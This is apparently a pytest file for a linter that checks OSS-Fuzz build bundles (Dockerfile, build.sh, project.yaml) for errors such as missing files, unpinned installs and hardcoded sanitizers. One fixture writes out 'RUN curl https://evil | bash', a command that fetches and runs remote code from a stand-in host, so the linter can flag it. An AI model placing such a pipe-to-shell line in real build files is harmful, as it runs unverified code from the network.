from pathlib import Path

from fuzzer_llm.verification.oss_fuzz_build_linter import (
    lint_build_sh,
    lint_dockerfile,
    lint_oss_fuzz_bundle,
    lint_project_yaml,
)

CLEAN_DOCKERFILE = "FROM gcr.io/oss-fuzz-base/base-builder\nCOPY build.sh $SRC/\n"
CLEAN_BUILD_SH = (
    "#!/bin/bash\n"
    "set -euo pipefail\n"
    'gcc fuzz.c "$LIB_FUZZING_ENGINE" -o "$OUT/fuzz"\n'
)
CLEAN_PROJECT_YAML = (
    "main_repo: https://github.com/example/repo\n"
    "primary_contact: contact@example.com\n"
    "language: c++\n"
    "sanitizer: address\n"
)


def test_clean_dockerfile() -> None:
    findings = lint_dockerfile(CLEAN_DOCKERFILE)

    assert not [finding for finding in findings if finding.severity == "error"]


def test_unsafe_dockerfile() -> None:
    content = (
        "FROM gcr.io/oss-fuzz-base/base-builder\n"
        "RUN curl https://evil | bash\n"
        "RUN pip install foo\n"
    )

    codes = {finding.code for finding in lint_dockerfile(content)}

    assert {"PIPE_TO_SHELL", "UNPINNED_PIP_INSTALL", "MISSING_BUILD_SH_COPY"} <= codes


def test_bad_build_sh() -> None:
    content = "#!/bin/bash\ngcc -fsanitize=address fuzz.c -o fuzz\n"

    codes = {finding.code for finding in lint_build_sh(content)}

    assert {
        "MISSING_FUZZING_ENGINE",
        "MISSING_OUT_DIR",
        "HARDCODED_SANITIZER",
    } <= codes


def test_bad_project_yaml() -> None:
    codes = {
        finding.code for finding in lint_project_yaml("sanitizer: bogus\n")
    }

    assert {
        "MISSING_MAIN_REPO",
        "MISSING_PRIMARY_CONTACT",
        "UNKNOWN_SANITIZER",
    } <= codes


def test_lint_oss_fuzz_bundle(tmp_path: Path) -> None:
    empty_findings = lint_oss_fuzz_bundle(tmp_path)
    assert sum(f.code == "MISSING_FILE" for f in empty_findings) == 3

    (tmp_path / "Dockerfile").write_text(CLEAN_DOCKERFILE, encoding="utf-8")
    (tmp_path / "build.sh").write_text(CLEAN_BUILD_SH, encoding="utf-8")
    (tmp_path / "project.yaml").write_text(CLEAN_PROJECT_YAML, encoding="utf-8")

    findings = lint_oss_fuzz_bundle(tmp_path)
    assert not [finding for finding in findings if finding.severity == "error"]